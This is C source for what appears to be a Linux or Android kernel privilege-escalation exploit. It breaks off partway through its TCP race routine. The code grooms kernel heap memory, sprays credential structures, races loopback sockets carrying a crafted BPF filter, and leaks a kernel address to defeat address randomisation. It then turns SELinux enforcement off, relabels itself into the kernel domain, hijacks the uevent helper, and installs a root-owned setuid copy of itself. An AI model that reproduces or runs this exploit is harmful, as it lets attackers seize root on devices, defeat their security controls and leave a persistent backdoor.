#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <linux/filter.h>
#include <limits.h>
#include <netinet/in.h>
#include <netinet/tcp.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdatomic.h>
#include <stdbool.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ipc.h>
#include <sys/mman.h>
#include <sys/msg.h>
#include <sys/resource.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/uio.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#include "combo_target.h"

#ifndef SYS_setfsuid
#define SYS_setfsuid 151
#endif
#ifndef SYS_setfsgid
#define SYS_setfsgid 152
#endif

#define CM_TRIGGER_COUNT 5200
#define CM_FLUSH_COUNT 420
#define CM_TRIGGER_INTERVAL_US 1500
#define CM_HOLE_WAIT_MS 60
#define CM_POST_RESERVE_US 40000
#define CM_LATE_PRESSURE_MIB 220
#define CM_ROOT_HELPER_MODE 04711
#define CM_MAX_ATTEMPTS 4
#define CM_LEAK_ROUNDS 16
#define CM_LEAK_RETRY_US 15000
#define CM_LEAK_STAGE_ATTEMPTS 8
#define CM_LEAK_PORT_OFFSET 0x400U
#define CM_PIN_CPUS 4

#define CM_FINAL_STAGES 5
#define CM_QUEUE_COUNT 40
#define CM_MSGS_PER_QUEUE 32
#define CM_MSGS_PER_CPU 308
#define CM_QUEUES_PER_CPU 10
#define CM_MSG_TEXT 464
#define CM_GUARD_COUNT 1648
#define CM_FIRST_DRAIN 448
#define CM_RECLAIM_CPUS 4
#define CM_RECLAIM_GUARDS_PER_CPU 140
#define CM_BASE_PORT 20000
#define CM_PORT_GAP 4096
#define CM_RACE_DELAY_US 8
#define CM_RACE_LEAD_NS 10000ULL
#define CM_FILTER_INSNS 4096
#define CM_FILTER_HOT_INSNS 4082
#define CM_FILTER_PAY_INSNS 2048
#define CM_FILTER_X_DIVS 95
#define CM_LOST_LEN 96
#define CM_OOO_LEN 64
#define CM_POST_PURGE_US 200000
#define CM_SETTLE_US 1000
#define CM_MAX_PIPES 768
#define CM_LEAK_PIPES 384
#define CM_PIPE_FILL 8193
#define CM_LEAK_PIPE_SIZE 131072UL
#define CM_LEAK_PEEK_MAX 4096U
#define CM_LEAK_SETTLE_US 30000
#define CM_WPRIM_ATTEMPTS 8

struct cm_profile {
	int victims;
	int hole_multiplier;
};

static const struct cm_profile cm_profiles[CM_MAX_ATTEMPTS] = {
	{ 6800, 4 },
	{ 9000, 3 },
	{ 3400, 8 },
	{ 6800, 4 },
};

struct cm_shared {
	atomic_int victims_pinned;
	atomic_int credential_phase;
	atomic_int allocations_completed;
	atomic_int probe_gate;
	atomic_int winner_pid;
	atomic_int stage_one_done;
	atomic_int stop;
};

struct cm_victim {
	int index;
	atomic_int ready;
	atomic_int released;
};

struct cm_closer {
	int child_fd;
};

struct cm_pair {
	int tx;
	int rx;
};

struct cm_message {
	long type;
	unsigned char text[CM_MSG_TEXT];
};

struct cm_lane {
	int fd;
	int cpu;
	bool sender;
	struct sockaddr_in6 dest;
	uint64_t start_ns;
	atomic_int ready;
	atomic_int go;
	atomic_int done;
	int error;
};

struct cm_old {
	uint16_t port;
	int cpu;
	int fd;
	atomic_int ready;
	atomic_int go;
	atomic_int armed;
	atomic_int error;
};

static struct cm_shared g_shared;
static int g_queues[CM_QUEUE_COUNT];
static unsigned int g_queues_made;
static int g_victim_fd = -1;
static struct sockaddr_in6 g_victim_addr;
static uint64_t g_slide;
static uint64_t g_text_base;
static int g_control_read = -1;
static int g_control_write = -1;
static char g_self_path[PATH_MAX];
static char g_helper_path[PATH_MAX];

static uint64_t cm_now_ns(void)
{
	struct timespec ts;

	clock_gettime(CLOCK_MONOTONIC, &ts);
	return (uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec;
}

static void cm_pause_us(long us)
{
	struct timespec ts = { .tv_sec = us / 1000000L,
			       .tv_nsec = (us % 1000000L) * 1000L };

	nanosleep(&ts, NULL);
}

static int cm_pin(int cpu)
{
	cpu_set_t set;

	CPU_ZERO(&set);
	CPU_SET(cpu % CM_PIN_CPUS, &set);
	return sched_setaffinity(0, sizeof(set), &set);
}

static int cm_cred_alloc(void)
{
	uid_t uid = getuid();
	gid_t gid = getgid();

	if (setresuid(uid, uid, uid))
		return errno;
	if (setresgid(gid, gid, gid))
		return errno;
	return 0;
}

static int cm_cred_is_root(void)
{
	uid_t ruid, euid, suid;
	gid_t rgid, egid, sgid;

	if (getresuid(&ruid, &euid, &suid) || getresgid(&rgid, &egid, &sgid))
		return 0;
	if ((uid_t)syscall(SYS_setfsuid, (uid_t)-1) != 0)
		return 0;
	if ((gid_t)syscall(SYS_setfsgid, (gid_t)-1) != 0)
		return 0;
	return ruid == 0 && euid == 0 && suid == 0 && rgid == 0 && egid == 0 &&
	       sgid == 0;
}

static int cm_cred_fsuid_root(void)
{
	return (uid_t)syscall(SYS_setfsuid, (uid_t)-1) == 0;
}

static int cm_read_root_file(void)
{
	char buffer[64];
	int fd = open(CM_ROOT_ONLY_PATH, O_RDONLY | O_CLOEXEC);
	ssize_t got;

	if (fd < 0)
		return 0;
	got = read(fd, buffer, sizeof(buffer));
	close(fd);
	return got > 0;
}

static uint64_t cm_leak_boot_id(void)
{
	char buf[96];
	unsigned char raw[16];
	uint64_t leaked = 0;
	int nibble = -1;
	int out = 0;
	ssize_t n;
	int fd;
	int i;

	fd = open(CM_BOOT_ID_PATH, O_RDONLY | O_CLOEXEC);
	if (fd < 0)
		return 0;
	n = read(fd, buf, sizeof(buf) - 1);
	close(fd);
	if (n <= 0)
		return 0;
	buf[n] = 0;
	for (i = 0; i < n; i++) {
		char c = buf[i];
		int v;

		if (c >= '0' && c <= '9')
			v = c - '0';
		else if (c >= 'a' && c <= 'f')
			v = c - 'a' + 10;
		else if (c >= 'A' && c <= 'F')
			v = c - 'A' + 10;
		else
			continue;
		if (nibble < 0) {
			nibble = v;
			continue;
		}
		if (out >= 16)
			break;
		raw[out++] = (unsigned char)((nibble << 4) | v);
		nibble = -1;
	}
	if (out != 16)
		return 0;
	for (i = 0; i < 8; i++)
		leaked |= (uint64_t)raw[i] << (i * 8);
	if (leaked >> 48 != CM_KERNEL_TAG)
		return 0;
	if (leaked < CM_STOCK_NFULNL_LOGGER)
		return 0;
	return leaked;
}

static int cm_leak_kaslr(void)
{
	uint64_t leaked;
	uint64_t stext;
	uint64_t delta;
	unsigned int round;

	if (!CM_STOCK_NFULNL_LOGGER || !CM_NFULNL_LOGGER_IMAGE_OFF)
		return -1;
	for (round = 0; round < CM_LEAK_ROUNDS; round++) {
		leaked = cm_leak_boot_id();
		if (!leaked) {
			cm_pause_us(CM_LEAK_RETRY_US);
			continue;
		}
		stext = leaked - CM_NFULNL_LOGGER_IMAGE_OFF;
		delta = stext - CM_TEXT_BASE;
		if (delta & (CM_KASLR_ALIGN - 1))
			continue;
		if (delta > CM_KASLR_MAX_SLIDE)
			continue;
		g_slide = delta;
		g_text_base = stext;
		return 0;
	}
	return -1;
}

static int cm_selinux_enforcing(void)
{
	char buffer[8];
	int fd = open(CM_SELINUX_ENFORCE_PATH, O_RDONLY | O_CLOEXEC);
	ssize_t got;

	if (fd < 0)
		return 0;
	got = read(fd, buffer, sizeof(buffer));
	close(fd);
	return got > 0 && buffer[0] == '1';
}

static int cm_selinux_relax(void)
{
	int fd = open(CM_SELINUX_ENFORCE_PATH, O_WRONLY | O_CLOEXEC);

	if (fd < 0)
		return -errno;
	if (write(fd, "0", 1) != 1) {
		close(fd);
		return -errno;
	}
	close(fd);
	return 0;
}

static int cm_selinux_set_domain(void)
{
	int fd = open(CM_SELINUX_ATTR_PATH, O_WRONLY | O_CLOEXEC);
	size_t length = strlen(CM_SELINUX_DOMAIN_LABEL);

	if (fd < 0)
		return -errno;
	if (write(fd, CM_SELINUX_DOMAIN_LABEL, length) != (ssize_t)length) {
		close(fd);
		return -errno;
	}
	close(fd);
	return 0;
}

static int cm_selinux_domain_is_kernel(void)
{
	char buffer[160];
	int fd = open(CM_SELINUX_ATTR_PATH, O_RDONLY | O_CLOEXEC);
	ssize_t got;

	if (fd < 0)
		return 0;
	got = read(fd, buffer, sizeof(buffer) - 1);
	close(fd);
	if (got <= 0)
		return 0;
	buffer[got] = 0;
	return strstr(buffer, "kernel") != NULL;
}

static int cm_selinux_post(void)
{
	if (!cm_selinux_enforcing())
		return 1;
	(void)cm_selinux_relax();
	if (cm_selinux_enforcing())
		(void)cm_selinux_set_domain();
	if (cm_selinux_domain_is_kernel())
		return 1;
	if (!cm_selinux_enforcing())
		return 1;
	return 0;
}

static int cm_helper_mode(int argc, char **argv)
{
	int in;
	int out;
	char buffer[32768];
	ssize_t got;

	if (argc < 2)
		return 0;
	if (strcmp(argv[1], "net") != 0 && strcmp(argv[1], "uevent") != 0 &&
	    strcmp(argv[1], "add") != 0 && strcmp(argv[1], "change") != 0 &&
	    strcmp(argv[1], "bind") != 0)
		return 0;
	{
		char self[PATH_MAX];
		char target[PATH_MAX];
		ssize_t slen;

		slen = readlink("/proc/self/exe", self, sizeof(self) - 1);
		if (slen <= 0)
			_exit(1);
		self[slen] = 0;
		if (snprintf(target, sizeof(target), "%s.real", self) >=
		    (int)sizeof(target))
			_exit(1);
		in = open(self, O_RDONLY | O_CLOEXEC);
		if (in < 0)
			_exit(1);
		out = open(target, O_WRONLY | O_CREAT | O_TRUNC |
			   O_CLOEXEC, 0700);
		if (out < 0) {
			close(in);
			_exit(1);
		}
		for (;;) {
			ssize_t done = 0;

			got = read(in, buffer, sizeof(buffer));
			if (got < 0) {
				if (errno == EINTR)
					continue;
				close(in);
				close(out);
				_exit(1);
			}
			if (got == 0)
				break;
			while (done < got) {
				ssize_t put = write(out, buffer + done,
						    (size_t)(got - done));

				if (put < 0) {
					if (errno == EINTR)
						continue;
					close(in);
					close(out);
					_exit(1);
				}
				done += put;
			}
		}
		close(in);
		close(out);
		(void)chown(target, 0, 0);
		(void)chmod(target, CM_ROOT_HELPER_MODE);
		_exit(0);
	}
}

static void cm_run_uevent_chain(void)
{
	char helper[PATH_MAX];
	char self[PATH_MAX];
	ssize_t length;
	int fd;

	length = readlink("/proc/self/exe", self, sizeof(self) - 1);
	if (length <= 0)
		return;
	self[length] = 0;
	if (snprintf(helper, sizeof(helper), "%s", self) >=
	    (int)sizeof(helper))
		return;
	fd = open(CM_UEVENT_HELPER, O_WRONLY | O_CLOEXEC);
	if (fd < 0)
		return;
	if (write(fd, helper, strlen(helper) + 1) !=
	    (ssize_t)(strlen(helper) + 1)) {
		close(fd);
		return;
	}
	close(fd);
	fd = open(CM_UEVENT_TRIGGER, O_WRONLY | O_CLOEXEC);
	if (fd < 0)
		return;
	(void)write(fd, "add", 3);
	close(fd);
}

static int cm_wait_helper(void)
{
	char self[PATH_MAX];
	char target[PATH_MAX];
	struct stat st;
	ssize_t length;
	unsigned int i;

	length = readlink("/proc/self/exe", self, sizeof(self) - 1);
	if (length <= 0)
		return 0;
	self[length] = 0;
	if (snprintf(target, sizeof(target), "%s.real", self) >=
	    (int)sizeof(target))
		return 0;
	for (i = 0; i < 5000; i++) {
		if (!stat(target, &st) && st.st_uid == 0 &&
		    (st.st_mode & 07777) == (CM_ROOT_HELPER_MODE & 07777) &&
		    st.st_size > 0) {
			char *args[] = { target, NULL };
			char *env[] = {
				"PATH=/system/bin:/system/xbin:/sbin:/vendor/bin",
				"HOME=/",
				"UAR_COMBO_REEXEC=1",
				NULL
			};

			execve(target, args, env);
			return -1;
		}
		cm_pause_us(1000);
	}
	return 0;
}

static int cm_make_trigger(uint16_t port, int *parent_fd, int *child_fd)
{
	struct sockaddr_in6 addr6;
	struct sockaddr_in addr4;
	struct sockaddr unspec = { .sa_family = AF_UNSPEC };
	socklen_t len = sizeof(addr4);
	int one = 1;
	int zero = 0;
	int family = AF_INET;
	int lfd = -1;
	int cfd = -1;
	int sfd = -1;
	int wfd = -1;
	int c2fd = -1;
	uint16_t child_port = 0;

	lfd = socket(AF_INET6, SOCK_STREAM | SOCK_CLOEXEC, 0);
	if (lfd < 0)
		return -1;
	setsockopt(lfd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
	setsockopt(lfd, IPPROTO_IPV6, IPV6_V6ONLY, &zero, sizeof(zero));
	memset(&addr6, 0, sizeof(addr6));
	addr6.sin6_family = AF_INET6;
	addr6.sin6_addr = in6addr_loopback;
	addr6.sin6_port = htons(port);
	if (bind(lfd, (struct sockaddr *)&addr6, sizeof(addr6)) ||
	    listen(lfd, 4))
		goto fail;
	cfd = socket(AF_INET6, SOCK_STREAM | SOCK_CLOEXEC, 0);
	if (cfd < 0 || connect(cfd, (struct sockaddr *)&addr6, sizeof(addr6)))
		goto fail;
	sfd = accept(lfd, NULL, NULL);
	if (sfd < 0)
		goto fail;
	if (setsockopt(sfd, IPPROTO_IPV6, IPV6_ADDRFORM, &family,
		       sizeof(family)))
		goto fail;
	if (connect(sfd, &unspec, sizeof(unspec)) && errno != EAFNOSUPPORT &&
	    errno != EINVAL)
		goto fail;
	setsockopt(sfd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one));
	if (getsockname(sfd, (struct sockaddr *)&addr4, &len) == 0)
		child_port = ntohs(addr4.sin_port);
	memset(&addr4, 0, sizeof(addr4));
	addr4.sin_family = AF_INET;
	addr4.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
	addr4.sin_port = htons(child_port);
	if (bind(sfd, (struct sockaddr *)&addr4, sizeof(addr4)) ||
	    listen(sfd, 4))
		goto fail;
	wfd = socket(AF_INET, SOCK_STREAM | SOCK_CLOEXEC, 0);
	if (wfd < 0 || connect(wfd, (struct sockaddr *)&addr4, sizeof(addr4)))
		goto fail;
	c2fd = accept(sfd, NULL, NULL);
	if (c2fd < 0)
		goto fail;
	close(wfd);
	close(cfd);
	close(lfd);
	*parent_fd = sfd;
	*child_fd = c2fd;
	return 0;
fail:
	if (c2fd >= 0)
		close(c2fd);
	if (wfd >= 0)
		close(wfd);
	if (sfd >= 0)
		close(sfd);
	if (cfd >= 0)
		close(cfd);
	if (lfd >= 0)
		close(lfd);
	return -1;
}

static void *cm_victim_main(void *opaque)
{
	struct cm_victim *victim = opaque;

	cm_pin(victim->index % CM_PIN_CPUS);
	(void)cm_cred_alloc();
	atomic_store(&victim->ready, 1);
	atomic_fetch_add(&g_shared.victims_pinned, 1);
	while (!atomic_load(&victim->released)) {
		if (atomic_load(&g_shared.stop))
			return NULL;
		cm_pause_us(200);
	}
	while (atomic_load(&g_shared.credential_phase) != 1) {
		if (atomic_load(&g_shared.stop))
			return NULL;
		cm_pause_us(500);
	}
	(void)cm_cred_alloc();
	atomic_fetch_add(&g_shared.allocations_completed, 1);
	while (!atomic_load(&g_shared.probe_gate)) {
		if (atomic_load(&g_shared.stop))
			return NULL;
		cm_pause_us(500);
	}
	for (;;) {
		if (atomic_load(&g_shared.stop))
			return NULL;
		if (cm_cred_fsuid_root()) {
			int expected = 0;
			int owner = (int)getpid();

			if (atomic_compare_exchange_strong(&g_shared.winner_pid,
							   &expected, owner)) {
				(void)cm_read_root_file();
				(void)cm_selinux_post();
				cm_run_uevent_chain();
				atomic_store(&g_shared.stage_one_done, 1);
			}
			for (;;)
				pause();
		}
		cm_pause_us(2000);
	}
	return NULL;
}

static void *cm_closer_main(void *opaque)
{
	struct cm_closer *closer = opaque;
	char token;

	if (read(g_control_read, &token, 1) != 1)
		return NULL;
	if (closer->child_fd >= 0) {
		close(closer->child_fd);
		closer->child_fd = -1;
	}
	return NULL;
}

static int cm_reserve_listeners(int count, int **out)
{
	int *fds = calloc((size_t)count, sizeof(int));
	int made = 0;
	int i;

	if (!fds)
		return -1;
	for (i = 0; i < count; i++) {
		struct sockaddr_in6 addr;
		int fd;

		fds[i] = -1;
		fd = socket(AF_INET6, SOCK_STREAM | SOCK_CLOEXEC, 0);
		if (fd < 0)
			break;
		memset(&addr, 0, sizeof(addr));
		addr.sin6_family = AF_INET6;
		addr.sin6_addr = in6addr_loopback;
		if (bind(fd, (struct sockaddr *)&addr, sizeof(addr)) ||
		    listen(fd, 1)) {
			close(fd);
			break;
		}
		fds[i] = fd;
		made++;
	}
	*out = fds;
	return made;
}

static void cm_free_reserve(int *fds, int count)
{
	int i;

	if (!fds)
		return;
	for (i = 0; i < count; i++) {
		if (fds[i] >= 0)
			close(fds[i]);
	}
	free(fds);
}

static int cm_groom_holes(int victims, int multiplier)
{
	long total = (long)victims * (long)multiplier;
	long i;

	for (i = 0; i < total; i++) {
		pid_t pid = fork();

		if (pid == 0) {
			(void)cm_cred_alloc();
			_exit(0);
		}
		if (pid > 0)
			(void)waitpid(pid, NULL, 0);
	}
	return 0;
}

static int cm_stage_one(const struct cm_profile *profile)
{
	struct cm_victim *victims = NULL;
	pthread_t *victim_ids = NULL;
	struct cm_closer *closers = NULL;
	pthread_t *closer_ids = NULL;
	int *parent_fds = NULL;
	int *child_fds = NULL;
	int *reserve = NULL;
	int reserve_count = 0;
	void *pressure = NULL;
	size_t pressure_bytes;
	int created = 0;
	int made = 0;
	int ret = -1;
	int i;

	pressure_bytes = (size_t)CM_LATE_PRESSURE_MIB * 1024U * 1024U;
	victims = calloc((size_t)profile->victims, sizeof(*victims));
	victim_ids = calloc((size_t)profile->victims, sizeof(pthread_t));
	closers = calloc(CM_TRIGGER_COUNT, sizeof(*closers));
	closer_ids = calloc(CM_TRIGGER_COUNT, sizeof(pthread_t));
	parent_fds = calloc(CM_TRIGGER_COUNT, sizeof(int));
	child_fds = calloc(CM_TRIGGER_COUNT, sizeof(int));
	if (!victims || !victim_ids || !closers || !closer_ids || !parent_fds ||
	    !child_fds)
		goto done;
	for (i = 0; i < CM_TRIGGER_COUNT; i++) {
		parent_fds[i] = -1;
		child_fds[i] = -1;
		closers[i].child_fd = -1;
	}

	pressure = mmap(NULL, pressure_bytes, PROT_READ | PROT_WRITE,
			MAP_PRIVATE | MAP_ANONYMOUS | MAP_POPULATE, -1, 0);
	if (pressure == MAP_FAILED)
		pressure = NULL;
	else {
		madvise(pressure, pressure_bytes, MADV_NOHUGEPAGE);
		memset(pressure, 0x41, pressure_bytes);
	}
	reserve_count = cm_reserve_listeners(CM_FLUSH_COUNT, &reserve);

	for (i = 0; i < profile->victims; i++) {
		victims[i].index = i;
		atomic_init(&victims[i].ready, 0);
		atomic_init(&victims[i].released, 0);
		if (pthread_create(&victim_ids[i], NULL, cm_victim_main,
				   &victims[i]))
			break;
		created++;
	}
	if (created < profile->victims / 2)
		goto done;
	for (i = 0; i < created; i++)
		while (!atomic_load(&victims[i].ready)) {
			if (atomic_load(&g_shared.stop))
				goto done;
			cm_pause_us(200);
		}
	for (i = 0; i < created; i++)
		atomic_store(&victims[i].released, 1);
	cm_pause_us(100000);

	for (i = 0; i < CM_TRIGGER_COUNT; i++) {
		if (cm_make_trigger((uint16_t)(CM_BASE_PORT + i),
				    &parent_fds[i], &child_fds[i]))
			break;
		made++;
	}
	if (made < 16)
		goto done;
	for (i = 0; i < made; i++) {
		if (parent_fds[i] >= 0) {
			close(parent_fds[i]);
			parent_fds[i] = -1;
		}
	}
	cm_pause_us(2000000);
	cm_free_reserve(reserve, reserve_count);
	reserve = NULL;
	reserve_count = 0;
	cm_pause_us(CM_POST_RESERVE_US);
	if (pressure) {
		munmap(pressure, pressure_bytes);
		pressure = NULL;
	}
	(void)cm_groom_holes(created, profile->hole_multiplier);
	cm_pause_us((long)CM_HOLE_WAIT_MS * 1000L);
	atomic_store(&g_shared.credential_phase, 1);
	cm_pause_us(150000);
	atomic_store(&g_shared.probe_gate, 1);
	cm_pause_us(300000);

	for (i = 0; i < made; i++) {
		if (child_fds[i] < 0)
			continue;
		closers[i].child_fd = child_fds[i];
		child_fds[i] = -1;
		if (pthread_create(&closer_ids[i], NULL, cm_closer_main,
				   &closers[i])) {
			close(closers[i].child_fd);
			closers[i].child_fd = -1;
		}
	}
	for (i = 0; i < made; i++) {
		char token = 'X';

		if (write(g_control_write, &token, 1) != 1)
			break;
		cm_pause_us(CM_TRIGGER_INTERVAL_US);
		if (atomic_load(&g_shared.winner_pid))
			break;
	}
	for (i = 0; i < 250 && !atomic_load(&g_shared.winner_pid); i++)
		cm_pause_us(20000);
	ret = atomic_load(&g_shared.winner_pid) ? 0 : -1;
done:
	atomic_store(&g_shared.stop, 1);
	if (reserve)
		cm_free_reserve(reserve, reserve_count);
	if (pressure)
		munmap(pressure, pressure_bytes);
	for (i = 0; i < CM_TRIGGER_COUNT; i++) {
		if (parent_fds && parent_fds[i] >= 0)
			close(parent_fds[i]);
		if (child_fds && child_fds[i] >= 0)
			close(child_fds[i]);
	}
	free(victims);
	free(victim_ids);
	free(closers);
	free(closer_ids);
	free(parent_fds);
	free(child_fds);
	return ret;
}

static struct sock_filter cm_insn(uint16_t code, uint8_t jt, uint8_t jf,
				  uint32_t k)
{
	struct sock_filter insn = { code, jt, jf, k };

	return insn;
}

static int cm_build_filter(struct sock_filter *program)
{
	size_t index = 0;
	size_t jump_over_hot;
	unsigned int remaining;
	unsigned int i;

	program[index++] = cm_insn(BPF_LD | BPF_B | BPF_ABS, 0, 0, 12);
	program[index++] = cm_insn(BPF_ALU | BPF_RSH | BPF_K, 0, 0, 4);
	program[index++] = cm_insn(BPF_ALU | BPF_LSH | BPF_K, 0, 0, 2);
	program[index++] = cm_insn(BPF_MISC | BPF_TAX, 0, 0, 0);
	program[index++] = cm_insn(BPF_LD | BPF_W | BPF_LEN, 0, 0, 0);
	program[index++] = cm_insn(BPF_JMP | BPF_JGT | BPF_X, 1, 0, 0);
	program[index++] = cm_insn(BPF_RET | BPF_K, 0, 0, UINT32_MAX);
	program[index++] = cm_insn(BPF_LD | BPF_B | BPF_IND, 0, 0, 0);
	program[index++] = cm_insn(BPF_JMP | BPF_JEQ | BPF_K, 1, 0,
				   (uint32_t)'P');
	jump_over_hot = index++;
	remaining = CM_FILTER_HOT_INSNS - 1U;
	for (i = 0; i < CM_FILTER_PAY_INSNS; i++)
		program[index++] = cm_insn(BPF_LD | BPF_W | BPF_ABS, 0, 0,
					   SKF_AD_OFF + SKF_AD_PAY_OFFSET);
	remaining -= CM_FILTER_PAY_INSNS;
	program[index++] = cm_insn(BPF_LD | BPF_B | BPF_IND, 0, 0, 0);
	remaining--;
	program[index++] = cm_insn(BPF_LDX | BPF_IMM, 0, 0, 1);
	remaining--;
	for (i = 0; i < CM_FILTER_X_DIVS; i++)
		program[index++] = cm_insn(BPF_ALU | BPF_DIV | BPF_X, 0, 0, 0);
	remaining -= CM_FILTER_X_DIVS;
	for (i = 0; i < remaining; i++)
		program[index++] = cm_insn(BPF_ALU | BPF_MOD | BPF_K, 0, 0,
					   UINT32_MAX);
	program[index++] = cm_insn(BPF_ALU | BPF_LSH | BPF_K, 0, 0, 16);
	program[index++] = cm_insn(BPF_RET | BPF_A, 0, 0, 0);
	if (index > CM_FILTER_INSNS)
		return -EINVAL;
	program[jump_over_hot] =
		cm_insn(BPF_JMP | BPF_JA, 0, 0,
			(uint32_t)(index - jump_over_hot - 1U));
	program[index++] = cm_insn(BPF_JMP | BPF_JEQ | BPF_K, 0, 1,
				   (uint32_t)'L');
	program[index++] = cm_insn(BPF_RET | BPF_K, 0, 0, 0);
	program[index++] = cm_insn(BPF_RET | BPF_K, 0, 0, UINT32_MAX);
	if (index > CM_FILTER_INSNS)
		return -EINVAL;
	while (index < CM_FILTER_INSNS)
		program[index++] = cm_insn(BPF_RET | BPF_K, 0, 0, UINT32_MAX);
	return 0;
}

static int cm_make_victim_socket(const struct sock_filter *program,
				 uint16_t port, struct sockaddr_in6 *bound)
{
	struct sockaddr_in6 addr;
	struct sock_fprog fprog = { .len = CM_FILTER_INSNS,
				    .filter = (struct sock_filter *)program };
	socklen_t length = sizeof(*bound);
	int one = 1;
	int zero = 0;
	int timeout_ms = 65000;
	int fd;

	fd = socket(AF_INET6, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
	if (fd < 0)
		return -1;
	if (setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one)) ||
	    setsockopt(fd, IPPROTO_IPV6, IPV6_V6ONLY, &zero, sizeof(zero)) ||
	    setsockopt(fd, IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one)) ||
	    setsockopt(fd, IPPROTO_TCP, TCP_DEFER_ACCEPT, &one, sizeof(one)) ||
	    setsockopt(fd, IPPROTO_TCP, TCP_USER_TIMEOUT, &timeout_ms,
		       sizeof(timeout_ms)))
		goto fail;
	memset(&addr, 0, sizeof(addr));
	addr.sin6_family = AF_INET6;
	addr.sin6_port = htons(port);
	addr.sin6_addr = in6addr_any;
	if (bind(fd, (struct sockaddr *)&addr, sizeof(addr)) || listen(fd, 16))
		goto fail;
	if (setsockopt(fd, SOL_SOCKET, SO_ATTACH_FILTER, &fprog,
		       sizeof(fprog)))
		goto fail;
	if (getsockname(fd, (struct sockaddr *)bound, &length))
		goto fail;
	bound->sin6_addr = in6addr_loopback;
	return fd;
fail:
	close(fd);
	return -1;
}

static int cm_make_q(uint16_t port, struct sockaddr_in6 *bound)
{
	struct sockaddr_in6 addr;
	socklen_t length = sizeof(*bound);
	int one = 1;
	int timeout_ms = 65000;
	int fd;

	fd = socket(AF_INET6, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
	if (fd < 0)
		return -1;
	if (setsockopt(fd, SOL_SOCKET, SO_REUSEADDR, &one, sizeof(one)) ||
	    setsockopt(fd, IPPROTO_TCP, TCP_NODELAY, &one, sizeof(one)) ||
	    setsockopt(fd, IPPROTO_TCP, TCP_USER_TIMEOUT, &timeout_ms,
		       sizeof(timeout_ms)))
		goto fail;
	memset(&addr, 0, sizeof(addr));
	addr.sin6_family = AF_INET6;
	addr.sin6_port = htons(port);
	addr.sin6_addr = in6addr_any;
	if (bind(fd, (struct sockaddr *)&addr, sizeof(addr)) || listen(fd, 16))
		goto fail;
	if (getsockname(fd, (struct sockaddr *)bound, &length))
		goto fail;
	bound->sin6_addr = in6addr_loopback;
	return fd;
fail:
	close(fd);
	return -1;
}

static void *cm_old_main(void *opaque)
{
	struct cm_old *old = opaque;
	struct sockaddr_in6 addr;
	int fd;

	if (cm_pin(old->cpu))
		goto fail;
	memset(&addr, 0, sizeof(addr));
	addr.sin6_family = AF_INET6;
	addr.sin6_addr = in6addr_loopback;
	addr.sin6_port = htons(old->port);
	fd = socket(AF_INET6, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
	if (fd < 0)
		goto fail;
	old->fd = fd;
	if (connect(fd, (struct sockaddr *)&addr, sizeof(addr)) &&
	    errno != EINPROGRESS)
		goto fail;
	atomic_store(&old->ready, 1);
	while (!atomic_load(&old->go)) {
		if (atomic_load(&g_shared.stop))
			goto fail;
		asm volatile("" ::: "memory");
	}
	atomic_store(&old->armed, 1);
	if (send(fd, "P", 1, MSG_DONTWAIT | MSG_NOSIGNAL) != 1)
		atomic_store(&old->error, errno);
	return NULL;
fail:
	atomic_store(&old->error, errno ? errno : EIO);
	atomic_store(&old->ready, 1);
	atomic_store(&old->armed, 1);
	return NULL;
}

static void *cm_lane_main(void *opaque)
{
	struct cm_lane *lane = opaque;
	unsigned char lost[CM_LOST_LEN];
	unsigned char ooo[CM_OOO_LEN];
	int result;

	memset(lost, 'L', sizeof(lost));
	memset(ooo, 'V', sizeof(ooo));
	if (cm_pin(lane->cpu)) {
		lane->error = errno;
		goto out;
	}
	atomic_store(&lane->ready, 1);
	while (!atomic_load(&lane->go)) {
		if (atomic_load(&g_shared.stop))
			goto out;
		asm volatile("" ::: "memory");
	}
	while (cm_now_ns() < lane->start_ns)
		asm volatile("" ::: "memory");
	result = connect(lane->fd, (struct sockaddr *)&lane->dest,
			sizeof(lane->dest));
	if (result && errno != EINPROGRESS && errno != EALREADY &&
	    errno != EISCONN && errno != EINTR) {
		lane->error = errno;
		goto out;
	}
	if (lane->sender) {
		if (send(lane->fd, lost, sizeof(lost),
			 MSG_DONTWAIT | MSG_NOSIGNAL) < 0)
			lane->error = errno;
		if (send(lane->fd, ooo, sizeof(ooo),
			 MSG_DONTWAIT | MSG_NOSIGNAL) < 0)
			lane->error = errno;
	}
out:
	atomic_store(&lane->done, 1);
	return NULL;
}

static int cm_tcp_race(const struct sock_filter *program,
		       uint16_t port_offset)
{
	struct sockaddr_in6 q_addr;
	struct sockaddr unspec = { .sa_family = AF_UNSPEC };
	struct cm_old old;
	struct cm_lane victim_lane;
	struct cm_lane q_lane;
	pthread_t old_id;
	pthread_t victim_id;
	pthread_t q_id;
	uint16_t victim_port = (uint16_t)(CM_BASE_PORT + 2048U + port_offset);
	uint16_t q_port = (uint16_t)(CM_BASE_PORT + 2048U + CM_PORT_GAP +
				     port_offset);
	int q_fd = -1;
	int ret = -1;
	unsigned int spins;

	memset(&old, 0, sizeof(old));
	memset(&victim_lane, 0, sizeof(victim_lane));
	memset(&q_lane, 0, sizeof(q_lane));
	if (g_victim_fd >= 0) {
		close(g_victim_fd);
		g_victim_fd = -1;
	}
	g_victim_fd = cm_make_victim_socket(program, victim_port,
					    &g_victim_addr);
	if (g_victim_fd < 0)
		return -1;
	q_fd = cm_make_q(q_port, &q_addr);
	if (q_fd < 0)
		goto done;
	old.port = ntohs(g_victim_addr.sin6_port);
	old.cpu = 1;
	victim_lane.fd = g_victim_fd;
	victim_lane.cpu = 2;
	victim_lane.sender = false;
	victim_lane.dest = q_addr;
	q_lane.fd = q_fd;
	q_lane.cpu = 3;
	q_lane.sender = true;
	q_lane.dest = g_victim_addr;
